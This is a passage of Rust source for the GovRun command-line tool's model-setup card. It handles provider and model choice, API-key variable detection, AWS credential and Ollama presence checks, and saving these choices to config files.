        .ok_or_else(|| format!("{}: [decision] confirmed is not a list", path.display()))?;
    if !list.iter().any(|x| x.as_str() == Some(key.as_str())) {
        list.push(key);
    }
    write_atomic(&path, &doc.to_string()).map_err(|e| format!("{}: {e}", path.display()))
}

/// Records in the user config (`[egress] confirmed`) that the user
/// confirmed a repository's proposed `[egress] allow` and `[floor]
/// acknowledged`; `key` is [`govrun_govern::Policy::repo_confirm_key`].
pub fn save_repo_egress_confirmed(places: &Places, key: &str) -> Result<(), String> {
    let Some(path) = places.user.clone() else {
        return Err(format!(
            "could not determine the {} config directory",
            govrun_tui::PRODUCT
        ));
    };
    let text = read_optional(&path)?.unwrap_or_default();
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| format!("{}: {}", path.display(), one_line(&e.to_string())))?;
    let section = doc
        .entry("egress")
        .or_insert(toml_edit::Item::Table(toml_edit::Table::new()))
        .as_table_mut()
        .ok_or_else(|| format!("{}: [egress] is not a table", path.display()))?;
    let list = section
        .entry("confirmed")
        .or_insert(toml_edit::value(toml_edit::Array::new()))
        .as_array_mut()
        .ok_or_else(|| format!("{}: [egress] confirmed is not a list", path.display()))?;
    if !list.iter().any(|x| x.as_str() == Some(key)) {
        list.push(key);
    }
    write_atomic(&path, &doc.to_string()).map_err(|e| format!("{}: {e}", path.display()))
}

/// `text` without `[section] key`, everything else kept; a section left
/// empty is removed. Text that does not parse is an error.
pub fn remove_key(text: &str, section: &str, key: &str) -> Result<String, String> {
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| one_line(&e.to_string()))?;
    let Some(t) = doc.get_mut(section).and_then(|i| i.as_table_like_mut()) else {
        return Ok(text.to_string());
    };
    if t.remove(key).is_none() {
        return Ok(text.to_string());
    }
    if t.is_empty() {
        doc.remove(section);
    }
    Ok(doc.to_string())
}

/// The offline profile of `docs/offline.md`: the LLM is a local Ollama
/// model and the user's config turns search off (`[search] provider =
/// "off"`). Under it a configured decision model is not used.
pub fn offline_profile(llm: &str, user_config: Option<&str>) -> bool {
    let local = Catalog::bundled()
        .get(llm)
        .map(|m| m.api)
        .unwrap_or_else(|| ProviderKind::infer(llm))
        == ProviderKind::Ollama;
    let search_off = user_config
        .and_then(|t| t.parse::<toml::Table>().ok())
        .and_then(|t| {
            t.get("search")
                .and_then(|s| s.get("provider"))
                .and_then(|p| p.as_str())
                .map(|p| p.trim().eq_ignore_ascii_case("off"))
        })
        .unwrap_or(false);
    local && search_off
}

/// [`DECISION_NEEDS_LLM`] when the choice names a decision model and no
/// LLM can run: the start refuses with it.
pub fn decision_without_llm(
    cli_model: Option<&str>,
    choice: &Choice,
    env: &Env,
) -> Option<&'static str> {
    (choice.decision.is_some() && usable_model(cli_model, choice, env).is_none())
        .then_some(DECISION_NEEDS_LLM)
}

/// [`ollama_reachable`] waiting at most `wait`.
pub fn ollama_reachable_within(wait: Duration) -> bool {
    OLLAMA_ADDR
        .parse()
        .ok()
        .is_some_and(|a| std::net::TcpStream::connect_timeout(&a, wait).is_ok())
}

/// True when a local Ollama answers on [`OLLAMA_ADDR`].
pub fn ollama_reachable() -> bool {
    OLLAMA_ADDR.parse().ok().is_some_and(|a| {
        std::net::TcpStream::connect_timeout(&a, Duration::from_millis(200)).is_ok()
    })
}

/// What the environment offers.
pub struct Env<'a> {
    pub var: &'a dyn Fn(&str) -> Option<String>,
    pub ollama: bool,
}

impl Env<'_> {
    /// A cheap sign that AWS credentials are configured: one of the
    /// credential variables, or an AWS config or credentials file in the
    /// home folder (existence only; GovRun reads nothing from them).
    pub fn aws_signal(&self) -> bool {
        self.aws_signal_text().is_some()
    }

    /// [`Env::aws_signal`] as words for a list or the card: the profile
    /// name (`AWS_PROFILE=work`), the variable that is set (never its
    /// value) or the file found; `None` without a signal.
    pub fn aws_signal_text(&self) -> Option<String> {
        const VARS: [&str; 4] = [
            "AWS_ACCESS_KEY_ID",
            "AWS_PROFILE",
            "AWS_WEB_IDENTITY_TOKEN_FILE",
            "AWS_CONTAINER_CREDENTIALS_RELATIVE_URI",
        ];
        if let Some(v) = VARS.iter().find(|v| self.has(v)) {
            return Some(if *v == "AWS_PROFILE" {
                let name = (self.var)(v).unwrap_or_default();
                format!("AWS_PROFILE={}", govrun_tui::sanitize(name.trim()))
            } else {
                format!("{v} set")
            });
        }
        let home = (self.var)("HOME").or_else(|| (self.var)("USERPROFILE"));
        let dir = Path::new(&home.filter(|h| !h.trim().is_empty())?).join(".aws");
        ["credentials", "config"]
            .into_iter()
            .find(|f| dir.join(f).exists())
            .map(|f| format!("~/.aws/{f}"))
    }

    /// Where the Bedrock region would come from: `region us-east-1 from
    /// AWS_REGION`, `region from the profile` (an AWS profile or config
    /// is there) or `set AWS_REGION`.
    pub fn aws_region_note(&self) -> String {
        for var in ["AWS_REGION", "AWS_DEFAULT_REGION"] {
            if let Some(r) = (self.var)(var)
                && govrun_provider::valid_region(r.trim())
            {
                return format!("region {} from {var}", r.trim());
            }
        }
        let config = (self.var)("HOME")
            .or_else(|| (self.var)("USERPROFILE"))
            .filter(|h| !h.trim().is_empty())
            .is_some_and(|h| Path::new(&h).join(".aws").join("config").exists());
        if self.has("AWS_PROFILE") || config {
            "region from the profile".to_string()
        } else if self.aws_signal() {
            "set AWS_REGION".to_string()
        } else {
            "no AWS credentials".to_string()
        }
    }

    fn has(&self, var: &str) -> bool {
        !var.is_empty() && (self.var)(var).is_some_and(|v| !v.trim().is_empty())
    }
}

/// The model to run when one can run in this build: `--model`, the
/// choice's model, or the default when its key is present. `None` shows
/// the setup card.
pub fn usable_model(cli_model: Option<&str>, choice: &Choice, env: &Env) -> Option<String> {
    if choice.error.is_some() {
        return None;
    }
    let cli = cli_model.map(str::trim).filter(|m| !m.is_empty());
    if let Some(m) = cli.or(choice.model.as_deref()) {
        // A catalog model sold by an OpenAI-compatible provider needs its
        // own key variable (`DEEPSEEK_API_KEY`), nothing else.
        if let Some(var) = Catalog::bundled()
            .get(m)
            .filter(|i| i.compatible_endpoint().is_some())
            .and_then(|i| i.key_env.clone())
        {
            return env.has(&var).then(|| m.to_string());
        }
        let provider = choice
            .provider
            .as_deref()
            .and_then(Provider::parse)
            .filter(|_| cli.is_none())
            .unwrap_or_else(|| Provider::of_model(m));
        if !provider.runnable() {
            return None;
        }
        // Bedrock signs with the AWS credential chain, not a key variable:
        // usable when the environment shows AWS credentials are set up.
        if provider == Provider::Bedrock {
            return env.aws_signal().then(|| m.to_string());
        }
        // A local Ollama needs its server, not a key.
        if provider == Provider::Ollama {
            return env.ollama.then(|| m.to_string());
        }
        let var = choice
            .key_env
            .clone()
            .unwrap_or_else(|| provider.default_key_env().to_string());
        return env.has(&var).then(|| m.to_string());
    }
    if !choice.is_empty() {
        return None;
    }
    let var = choice
        .key_env
        .clone()
        .unwrap_or_else(|| Provider::Anthropic.default_key_env().to_string());
    env.has(&var)
        .then(|| govrun_core::NATIVE_DEFAULT_MODEL.to_string())
}

/// The choice a resume runs on: the session log's model and provider
/// (`provider` `None` for an older log: inferred from the model). The
/// user's `key_env` stays only when it is for that same provider.
pub fn resume_choice(choice: &Choice, model: &str, provider: Option<&str>) -> Choice {
    let logged = provider
        .and_then(Provider::parse)
        .unwrap_or_else(|| Provider::of_model(model));
    let current = choice
        .provider
        .as_deref()
        .and_then(Provider::parse)
        .or_else(|| choice.model.as_deref().map(Provider::of_model))
        .unwrap_or(Provider::Anthropic);
    Choice {
        provider: Some(logged.key().to_string()),
        model: Some(model.to_string()),
        key_env: choice.key_env.clone().filter(|_| current == logged),
        ..choice.clone()
    }
}

/// What a resume's model needs when it cannot run: its key variable, or
/// AWS credentials, or a reachable Ollama.
pub fn resume_needs(choice: &Choice) -> String {
    let model = choice.model.as_deref().unwrap_or_default();
    if let Some(var) = Catalog::bundled()
        .get(model)
        .filter(|i| i.compatible_endpoint().is_some())
        .and_then(|i| i.key_env.clone())
    {
        return var;
    }
    match choice
        .provider
        .as_deref()
        .and_then(Provider::parse)
        .unwrap_or_else(|| Provider::of_model(model))
    {
        Provider::Bedrock => "AWS credentials".to_string(),
        Provider::Ollama => "a running Ollama".to_string(),
        p => choice
            .key_env
            .clone()
            .unwrap_or_else(|| p.default_key_env().to_string()),
    }
}

/// One model the pickers list.
#[derive(Debug, Clone, PartialEq)]
pub struct ModelRow {
    pub id: String,
    pub provider: &'static str,
    pub window: String,
    pub price: String,
    /// This build can run it.
    pub runnable: bool,
}

impl ModelRow {
    /// `claude-sonnet-5   anthropic   1M   $2 / $10`, marked when this
    /// build cannot run it.
    pub fn line(&self, id_w: usize) -> String {
        let mut l = format!(
            "{:<id_w$}  {:<9}  {:>6}  {}",
            self.id, self.provider, self.window, self.price
        );
        if !self.runnable {
            l.push_str(&format!("  · {NOT_IN_BUILD}"));
        }
        l
    }
}

/// Every catalog model, for `/model`'s picker.
pub fn catalog_rows() -> Vec<ModelRow> {
    Catalog::bundled()
        .iter()
        .map(|m| ModelRow {
            id: m.id.clone(),
            provider: govrun_provider::vendor(&m.provider).map_or(m.api.name(), |v| v.id),
            window: crate::window_text(m.context_window),
            price: m.price_text(),
            runnable: m.api.runs_in_this_build(),
        })
        .collect()
}

/// What choosing a card family sets: the provider and, for a catalog
/// vendor with its own endpoint, the vendor. `None` for a family this
/// build does not run (Google).
pub fn family_choice(f: &crate::choices::Family) -> Option<(Provider, Option<&'static str>)> {
    if !f.runnable {
        return None;
    }
    if let Some(v) = crate::choices::compatible_vendor(f) {
        return Some((Provider::OpenAi, Some(v)));
    }
    Provider::parse(f.key)
        .filter(|p| p.runnable())
        .map(|p| (p, None))
}

/// The catalog models a provider serves.
pub fn models_for(p: Provider) -> Vec<govrun_provider::ModelInfo> {
    let mut out: Vec<govrun_provider::ModelInfo> = Catalog::bundled()
        .iter()
        .filter(|m| m.provider == p.kind().name())
        .cloned()
        .collect();
    // Bedrock lists three families: the tested ones first, each
    // family together, cheapest first, so the card starts on the cheapest
    // model whose tool use has been smoke-tested.
    if p == Provider::Bedrock {
        out.sort_by(|a, b| {
            let key = |m: &govrun_provider::ModelInfo| {
                (m.tool_use_untested(), m.bedrock_family().map(|f| f.name()))
            };
            key(a)
                .cmp(&key(b))
                .then(a.input_per_mtok.total_cmp(&b.input_per_mtok))
                .then(a.id.cmp(&b.id))
        });
        // The card's default is pinned to the profile known to answer
        // calls on the owner's account: an availability answer is not
        // proof a model can be called.
        if let Some(i) = out.iter().position(|m| m.id == BEDROCK_DEFAULT) {
            let m = out.remove(i);
            out.insert(0, m);
        }
    }
    out
}

/// The setup card's default Bedrock model.
pub const BEDROCK_DEFAULT: &str = "us.anthropic.claude-haiku-4-5-20251001-v1:0";

/// The setup card's rows.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Field {
    Provider,
    Key,
    Model,
    /// The optional decision model beside the LLM (`none` by default).
    Decision,
}

/// The card's rows in Tab order.
const FIELD_ORDER: [Field; 4] = [Field::Provider, Field::Key, Field::Model, Field::Decision];

/// The decision models the card and `/model` offer, by id.
pub fn decision_ids() -> Vec<String> {
    Catalog::bundled()
        .decisions()
        .map(|d| d.id.clone())
        .collect()
}

/// What a key on the card asks for.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SetupAction {
    None,
    /// Enter: save the choice.
    Save,
    /// `r` (Ollama only): look for the local server again.
    Recheck,
    /// Esc: leave without running (exit 0).
    Quit,
    /// Ctrl-C twice within [`CTRL_C_WINDOW`]: leave without running, as
    /// an interrupt (exit 130).
    Interrupt,
}

/// How close together two Ctrl-C presses leave the card.
pub const CTRL_C_WINDOW: Duration = Duration::from_secs(2);

/// The setup card.
#[derive(Debug, Clone)]
pub struct SetupCard {
    pub provider: Provider,
    pub key_env: String,
    /// Index into [`SetupCard::models`], unless a model name was typed.
    pub model: usize,
    pub typed_model: String,
    /// A key variable typed on a non-vendor row, kept while a vendor
    /// chip is visited and restored when the user comes back.
    typed_key: Option<String>,
    pub field: Field,
    /// The key variable is set (`found`).
    pub key_found: bool,
    /// Saved, and the key is still missing.
    pub waiting_for_key: bool,
    /// The last error (a save, a parse, a choice this build cannot run).
    pub error: Option<String>,
    /// Warning rows (an ignored `key_env`).
    pub warnings: Vec<String>,
    /// The provider list's cursor, an index into
    /// [`crate::choices::setup_families`].
    pub prov_at: usize,
    /// The catalog vendor chosen (`deepseek`, `mistral`, ...) when the
    /// provider is one of the OpenAI-compatible providers with their own
    /// endpoint: its models, its key variable, its pinned base URL.
    pub vendor: Option<&'static str>,
    /// The line under the provider chips: the cursor's key note, model
    /// count and build word (see [`crate::choices::family_note`]).
    pub prov_note: String,
    /// Saved, the key still missing: what the card says on its way out
    /// (`saved to .govrun/policy.toml · …`).
    pub saved: Option<String>,
    /// The first Ctrl-C: a second within [`CTRL_C_WINDOW`] leaves.
    pub ctrl_c_at: Option<std::time::Instant>,
    /// Bedrock: the AWS signal found ([`Env::aws_signal_text`]), shown on
    /// the credentials row.
    pub aws: Option<String>,
    /// The decision row: 0 is `none`, `i` is [`decision_ids`]`[i - 1]`.
    pub decision: usize,
    /// The user's `[decision] key_env`, when set.
    pub decision_key_env: Option<String>,
    /// The picked decision model's key is set.
    pub decision_key_found: bool,
    /// The decision model the card opened with: a save that leaves it as
    /// it was writes nothing for it.
    decision_start: usize,
    /// `--resume` whose model cannot run now: the card's title line
    /// (`resuming 5b9bc2bf · claude-opus-5-5 needs ANTHROPIC_API_KEY`).
    /// Whatever model the card picks, the same session resumes.
    pub resuming: Option<String>,
}

impl SetupCard {
    /// A card prefilled from an earlier choice, if any.
    pub fn new(choice: &Choice, env: &Env) -> SetupCard {
        let saved = choice
            .provider
            .as_deref()
            .and_then(Provider::parse)
            .or_else(|| choice.model.as_deref().map(Provider::of_model));
        let mut error = choice.error.clone();
        let provider = match saved {
            Some(p) if p.runnable() => p,
            Some(p) => {
                error.get_or_insert(format!(
                    "the saved choice ({}) is {NOT_IN_BUILD}: pick an Anthropic model",
                    p.label()
                ));
                Provider::Anthropic
            }
            None => Provider::Anthropic,
        };
        let mut card = SetupCard {
            provider,
            key_env: choice
                .key_env
                .clone()
                .unwrap_or_else(|| provider.default_key_env().to_string()),
            model: 0,
            typed_model: String::new(),
            typed_key: None,
            field: Field::Model,
            key_found: false,
            waiting_for_key: !choice.is_empty() && saved.is_some_and(Provider::runnable),
            error,
            warnings: choice.warnings.clone(),
            prov_at: crate::choices::setup_families()
                .iter()
                .position(|f| f.key == provider.key())
                .unwrap_or(0),
            vendor: None,
            prov_note: String::new(),
            saved: None,
            ctrl_c_at: None,
            aws: None,
            decision: 0,
            decision_key_env: choice.decision_key_env.clone(),
            decision_key_found: false,
            decision_start: 0,
            resuming: None,
        };
        card.decision = choice
            .decision
            .as_deref()
            .and_then(|d| decision_ids().iter().position(|x| x == d))
            .map_or(0, |i| i + 1);
        card.decision_start = card.decision;
        // A saved model a catalog vendor sells (written as `/model`
        // writes it: provider `openai`, the vendor's model id) brings
        // back that vendor's chip, models and key variable.
        if let Some(v) = choice
            .model
            .as_deref()
            .and_then(|m| Catalog::bundled().get(m).cloned())
            .filter(|m| provider == Provider::OpenAi && m.compatible_endpoint().is_some())
            .and_then(|m| govrun_provider::vendor(&m.provider).map(|v| v.id))
            && let Some(i) = crate::choices::setup_families()
                .iter()
                .position(|f| f.key == v)
        {
            card.vendor = Some(v);
            card.prov_at = i;
            card.key_env = card.default_key().to_string();
        }
        // No saved model: the documented default is selected.
        card.model = card.default_index();
        if let Some(m) = choice.model.as_ref().filter(|_| saved == Some(provider)) {
            match card.models().iter().position(|x| x == m) {
                Some(i) => card.model = i,
                None => card.typed_model = m.clone(),
            }
        }
        card.recheck(env);
        card
    }

    /// The provider's default model's place in [`SetupCard::models`]:
    /// `claude-sonnet-5` for Anthropic (as `--help` says), else the first.
    pub fn default_index(&self) -> usize {
        let default = match self.provider {
            Provider::Anthropic => govrun_core::NATIVE_DEFAULT_MODEL,
            _ => "",
        };
        self.models().iter().position(|m| m == default).unwrap_or(0)
    }

    /// The family the card shows as chosen, an index into
    /// [`crate::choices::setup_families`]: the cursor's when it serves
    /// the provider (OpenAI and a compatible endpoint share one), else the
    /// provider's own.
    pub fn chosen_family(&self) -> Option<usize> {
        let fams = crate::choices::setup_families();
        if fams
            .get(self.prov_at)
            .is_some_and(|f| family_choice(f) == Some((self.provider, self.vendor)))
        {
            return Some(self.prov_at);
        }
        let key = self.vendor.unwrap_or(self.provider.key());
        fams.iter().position(|f| f.key == key)
    }

    /// The key variable the chosen provider reads by default: the
    /// vendor's own (`DEEPSEEK_API_KEY`), else the provider's.
    pub fn default_key(&self) -> &'static str {
        self.vendor
            .and_then(govrun_provider::vendor)
            .and_then(|v| v.key_env)
            .unwrap_or(self.provider.default_key_env())
    }

    /// The models the picker offers for the provider (a vendor's own
    /// when one is chosen).
    pub fn models(&self) -> Vec<String> {
        match self.vendor {
            Some(v) => Catalog::bundled()
                .iter()
                .filter(|m| m.provider == v)
                .map(|m| m.id.clone())
                .collect(),
            None => models_for(self.provider)
                .into_iter()
                .map(|m| m.id)
                .collect(),
        }
    }

    /// The models shown: those of the provider matching the typed filter.
    pub fn shown_models(&self) -> Vec<String> {
        let f = self.typed_model.trim().to_lowercase();
        self.models()
            .into_iter()
            .filter(|m| f.is_empty() || m.to_lowercase().contains(&f))
            .collect()
    }

    /// The chosen model id: the selected shown model, or the typed name
    /// when nothing in the catalog matches it.
    pub fn model_id(&self) -> String {
        let shown = self.shown_models();
        if let Some(m) = shown.get(self.model.min(shown.len().saturating_sub(1))) {
            return m.clone();
        }
        self.typed_model.trim().to_string()
    }

    /// Moves the provider cursor; landing on a provider this build runs
    /// chooses it.
    fn move_provider(&mut self, forward: bool, env: &Env) {
        let fams = crate::choices::setup_families();
        let n = fams.len();
        if n == 0 {
            return;
        }
        self.prov_at = if forward {
            (self.prov_at + 1) % n
        } else {
            (self.prov_at + n - 1) % n
        };
        if let Some((p, vendor)) = family_choice(&fams[self.prov_at])
            && (p, vendor) != (self.provider, self.vendor)
        {
            let old = self.default_key();
            // Leaving a non-vendor row: remember a typed variable.
            if self.vendor.is_none() {
                self.typed_key = Some(self.key_env.clone()).filter(|k| !k.is_empty() && k != old);
            }
            self.provider = p;
            self.vendor = vendor;
            // A vendor reads only its own variable; elsewhere a variable
            // the user typed is kept, and one typed before a vendor visit
            // comes back.
            if vendor.is_some() {
                self.key_env = self.default_key().to_string();
            } else if self.key_env.is_empty() || self.key_env == old {
                self.key_env = self
                    .typed_key
                    .clone()
                    .unwrap_or_else(|| self.default_key().to_string());
            }
            self.typed_model.clear();
            self.model = self.default_index();
        }
        self.recheck(env);
    }

    /// Reads the key variable again (this process's environment: a
    /// variable exported in the shell later is not seen until the next
    /// run).
    pub fn recheck(&mut self, env: &Env) {
        self.key_found = match self.provider {
            Provider::Ollama => env.ollama,
            Provider::Bedrock => env.aws_signal(),
            _ => env.has(&self.key_env),
        };
        self.aws = env.aws_signal_text();
        self.decision_key_found = self.decision_var().is_some_and(|v| env.has(&v));
        self.prov_note = crate::choices::setup_families()
            .get(self.prov_at)
            .map(|f| crate::choices::family_note(f, env, Some(&self.key_env)))
            .unwrap_or_default();
    }

    /// The decision model picked on the card, if any.
    pub fn decision_id(&self) -> Option<String> {
        self.decision
            .checked_sub(1)
            .and_then(|i| decision_ids().get(i).cloned())
    }

    /// The variable the picked decision model's key is read from.
    pub fn decision_var(&self) -> Option<String> {
        let id = self.decision_id()?;
        let info = Catalog::bundled().decision(&id)?.clone();
        Some(
            self.decision_key_env
                .clone()
                .unwrap_or_else(|| info.key_env.clone()),
        )
    }

    /// Moves the decision row by one, `none` included, wrapping.
    fn cycle_decision(&mut self, forward: bool, env: &Env) {
        let n = decision_ids().len() + 1;
        self.decision = if forward {
            (self.decision + 1) % n
        } else {
            (self.decision + n - 1) % n
        };
        self.recheck(env);
    }

    /// Whether the choice can run now.
    pub fn ready(&self) -> bool {
        self.provider.runnable() && self.key_found && !self.model_id().is_empty()
    }

    /// What the card says while the key is missing.
    pub fn waiting_line(&self) -> String {
        match self.provider {
            Provider::Ollama => format!("start Ollama ({OLLAMA_ADDR}) and press r to re-check"),
            Provider::Bedrock => AWS_NO_CREDENTIALS.to_string(),
            _ => format!("set {} in your shell, then run govrun again", self.key_env),
        }
    }

    /// Moves the model selection by `by` (±1 wraps; larger jumps stop at
    /// the ends).
    fn cycle_model(&mut self, by: isize) {
        let n = self.shown_models().len();
        if n == 0 {
            return;
        }
        let at = self.model.min(n - 1) as isize;
        self.model = self.model.min(n - 1);
        self.model = match by {
            1 => (self.model + 1) % n,
            -1 => (self.model + n - 1) % n,
            _ => (at + by).clamp(0, n as isize - 1) as usize,
        };
    }

    /// The keys that act on the current row, for the footer.
    pub fn hints(&self) -> Vec<(&'static str, &'static str)> {
        let mut h = match self.field {
            Field::Model => vec![("↑/↓ ←/→", "model"), ("type", "filter")],
            Field::Key => vec![("↑/↓ Tab/Shift-Tab", "row"), ("type", "the variable")],
            Field::Provider => vec![
                ("↑/↓ ←/→", "provider"),
                ("Tab/Shift-Tab", "next/previous row"),
            ],
            Field::Decision => vec![("←/→", "decision model"), ("↑/↓ Tab/Shift-Tab", "row")],
        };
        h.push(("Enter", "save"));
        h.push(("Esc", "quit"));
        if self.provider == Provider::Ollama {
            h.push(("r", "re-check ollama"));
        }
        // Four hints at most, as every footer: the row's second one gives way.
        while h.len() > crate::full::MAX_HINTS {
            h.remove(1);
        }
        h
    }

    /// A first Ctrl-C was pressed within [`CTRL_C_WINDOW`].
    pub fn ctrl_c_armed(&self) -> bool {
        self.ctrl_c_at.is_some_and(|t| t.elapsed() < CTRL_C_WINDOW)
    }

    /// Handles one key.
    pub fn on_key(&mut self, k: KeyEvent, env: &Env) -> SetupAction {
        if matches!(k.kind, KeyEventKind::Release | KeyEventKind::Repeat) {
            return SetupAction::None;
        }
        let ctrl = k.modifiers.contains(KeyModifiers::CONTROL);
        if ctrl && k.code == KeyCode::Char('c') {
            // Ctrl-C twice leaves, as everywhere else; the first says so.
            if self.ctrl_c_armed() {
                return SetupAction::Interrupt;
            }
            self.ctrl_c_at = Some(std::time::Instant::now());
            return SetupAction::None;
        }
        if k.code == KeyCode::Esc {
            return SetupAction::Quit;
        }
        let order = FIELD_ORDER;
        let n = order.len();
        let at = order.iter().position(|f| *f == self.field).unwrap_or(0);
        match k.code {
            // A row this build does not run (Bedrock without the feature,
            // Google): the reason, nothing saved, the card stays.
            KeyCode::Enter
                if self.field == Field::Provider
                    && !crate::choices::setup_families()
                        .get(self.prov_at)
                        .is_some_and(|f| f.runnable) =>
            {
                let label = crate::choices::setup_families()
                    .get(self.prov_at)
                    .map_or("that provider", |f| f.label);
                self.error = Some(if label == "Amazon Bedrock" {
                    format!("{label} is {BEDROCK_NOT_BUILT}")
                } else {
                    format!("{label} is {NOT_IN_BUILD}")
                });
            }
            // Bedrock without an AWS signal: the reason, and the card stays.
            KeyCode::Enter if self.provider == Provider::Bedrock && !self.key_found => {
                self.error = Some(AWS_NO_CREDENTIALS.to_string());
            }
            // Choosing a provider whose key is not set goes to the key row.
            KeyCode::Enter if self.field == Field::Provider && !self.key_found => {
                self.field = Field::Key;
            }
            KeyCode::Enter => return SetupAction::Save,
            KeyCode::Up | KeyCode::Down | KeyCode::Left | KeyCode::Right
                if self.field == Field::Provider =>
            {
                self.move_provider(matches!(k.code, KeyCode::Down | KeyCode::Right), env);
            }
            // On the model row every arrow (and PgUp/PgDn, Home/End)
            // changes the model; Tab and Shift-Tab move between rows. On
            // the other rows Up/Down move between rows too.
            KeyCode::Up | KeyCode::Down | KeyCode::Left | KeyCode::Right
                if self.field == Field::Model =>
            {
                let forward = matches!(k.code, KeyCode::Down | KeyCode::Right);
                self.cycle_model(if forward { 1 } else { -1 });
            }
            KeyCode::PageUp | KeyCode::Home if self.field == Field::Model => {
                self.cycle_model(-(self.models().len() as isize));
            }
            KeyCode::PageDown | KeyCode::End if self.field == Field::Model => {
                self.cycle_model(self.models().len() as isize);
            }
            KeyCode::Left | KeyCode::Right if self.field == Field::Decision => {
                self.cycle_decision(k.code == KeyCode::Right, env);
            }
            KeyCode::Up | KeyCode::BackTab => self.field = order[(at + n - 1) % n],
            KeyCode::Down | KeyCode::Tab => self.field = order[(at + 1) % n],
            // Only providers this build runs can be picked, and the key
            // row is typed.
            KeyCode::Left | KeyCode::Right => {}
            KeyCode::Backspace => match self.field {
                Field::Key if self.provider != Provider::Bedrock => {
                    self.key_env.pop();
                    self.recheck(env);
                }
                Field::Model => {
                    self.typed_model.pop();
                    self.model = 0;
                }
                Field::Provider | Field::Key | Field::Decision => {}
            },
            KeyCode::Char('r') if self.provider == Provider::Ollama && self.field != Field::Key => {
                return SetupAction::Recheck;
            }
            KeyCode::Char(c) if !ctrl => match self.field {
                // Bedrock has no key variable to type.
                Field::Key
                    if self.provider != Provider::Bedrock
                        && (c.is_ascii_alphanumeric() || c == '_') =>
                {
                    self.key_env.push(c.to_ascii_uppercase());
                    self.recheck(env);
                }
                Field::Model if !c.is_whitespace() => {
                    self.typed_model.push(c);
                    self.model = 0;
                }
                _ => {}
            },
            _ => {}
        }
        SetupAction::None
    }

    /// The key and model rows as (field, label, value, note).
    pub fn rows(&self) -> Vec<(Field, &'static str, String, String)> {
        let key_note = match self.provider {
            Provider::Ollama if self.key_found => format!("found at {OLLAMA_ADDR}"),
            Provider::Ollama => format!("not found at {OLLAMA_ADDR}"),
            _ if !valid_key_env(&self.key_env) => "use a name like MY_API_KEY".to_string(),
            _ if self.key_found => "found".to_string(),
            _ => "not found".to_string(),
        };
        let credentials = if self.provider == Provider::Bedrock {
            Some((
                self.aws
                    .clone()
                    .unwrap_or_else(|| "none: export AWS_PROFILE or AWS_ACCESS_KEY_ID".to_string()),
                if self.key_found { "found" } else { "not found" }.to_string(),
            ))
        } else {
            None
        };
        let n = self.shown_models().len();
        let model_note = if n > 1 {
            format!("←/→ {n} models")
        } else {
            String::new()
        };
        let key_row = match credentials {
            Some((value, note)) => (Field::Key, "aws creds", value, note),
            None => (
                Field::Key,
                "key",
                if self.key_env.is_empty() {
                    "-".to_string()
                } else {
                    self.key_env.clone()
                },
                key_note,
            ),
        };
        let decision_note = match self.decision_var() {
            None => format!(
                "←/→ {} decision models · optional, answers beside the LLM",
                decision_ids().len()
            ),
            Some(v) if self.decision_key_found => format!("{v} found"),
            Some(v) => format!("{v} not found"),
        };
        vec![
            key_row,
            (Field::Model, "model", self.model_id(), model_note),
            (
                Field::Decision,
                "decision",
                self.decision_id().unwrap_or_else(|| "none".to_string()),
                decision_note,
            ),
        ]
    }
}

/// Where a key on the card leaves the run.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Outcome {
    Stay,
    /// The choice is saved and usable: run this model.
    Run(String),
    /// Esc: exit 0, nothing printed.
    Quit,
    /// Ctrl-C twice: exit 130, nothing printed.
    Interrupted,
    /// The choice is saved but its key is not in the environment: leave,
    /// printing this line (`saved to .govrun/policy.toml · set … in your
    /// shell, then run govrun again`).
    Saved(String),
}

/// Applies one key to the card: Enter saves the non-secret choice (the
/// provider and model to the repository's policy, the key variable to the
/// user's config) and runs when the key is there.
pub fn step(card: &mut SetupCard, k: KeyEvent, places: &Places, env: &Env) -> Outcome {
    match card.on_key(k, env) {
        SetupAction::None => Outcome::Stay,
        SetupAction::Quit => Outcome::Quit,
        SetupAction::Interrupt => Outcome::Interrupted,
        SetupAction::Recheck => {
            card.recheck(env);
            if card.waiting_for_key && card.ready() {
                Outcome::Run(card.model_id())
            } else {
                Outcome::Stay
            }
        }
        SetupAction::Save => {
            let model = card.model_id();
            if model.is_empty() {
                card.error = Some("pick or type a model first".to_string());
                return Outcome::Stay;
            }
            if !card.provider.runnable() {
                card.error = Some(format!("{} is {NOT_IN_BUILD}", card.provider.label()));
                return Outcome::Stay;
            }
            if card.provider == Provider::Bedrock && !card.key_found {
                card.error = Some(AWS_NO_CREDENTIALS.to_string());
                return Outcome::Stay;
            }
            if card.provider != Provider::Bedrock && !valid_key_env(&card.key_env) {
                card.error = Some(format!(
                    "{} is not a key variable: use a name ending in _KEY, like MY_API_KEY",
                    card.key_env
                ));
                return Outcome::Stay;
            }
            // A catalog vendor (DeepSeek, Mistral, ...) is saved exactly
            // as `/model` saves its model: provider and model only; its
            // endpoint and key variable come pinned from the catalog entry.
            if let Some(v) = card.vendor.and_then(govrun_provider::vendor) {
                if Catalog::bundled()
                    .get(&model)
                    .is_none_or(|m| m.provider != v.id)
                {
                    card.error = Some(format!("pick a {} model from the list", v.name));
                    return Outcome::Stay;
                }
                if card.key_env != card.default_key() {
                    card.error = Some(format!(
                        "{} reads only {}: it cannot use another variable",
                        v.name,
                        card.default_key()
                    ));
                    return Outcome::Stay;
                }
            }
            let key_env =
                if card.key_env == card.default_key() || card.provider == Provider::Bedrock {
                    ""
                } else {
                    card.key_env.as_str()
                };
            let saved = save_choice(places, card.provider, &model, key_env).and_then(|()| {
                // The decision row, when it changed: the user's own config,
                // never the repository's policy (a committed policy must
                // not pick a paid vendor for everyone; `/decide off`
                // undoes it).
                if card.decision != card.decision_start {
                    save_decision(places, card.decision_id().as_deref(), false)?;
                    card.decision_start = card.decision;
                }
                Ok(())
            });
            match saved {
                Ok(()) => {
                    card.error = None;
                    card.recheck(env);
                    if card.ready() {
                        Outcome::Run(model)
                    } else if card.provider == Provider::Ollama {
                        // The key row, with its note, has the focus; `r`
                        // looks for the server again.
                        card.waiting_for_key = true;
                        card.field = Field::Key;
                        Outcome::Stay
                    } else {
                        // Nothing to wait for here: the key is read at
                        // start, so the card says where it saved and ends.
                        let line = format!(
                            "saved to {POLICY_FILE} · set {} in your shell, then run govrun again",
                            card.key_env
                        );
                        card.saved = Some(line.clone());
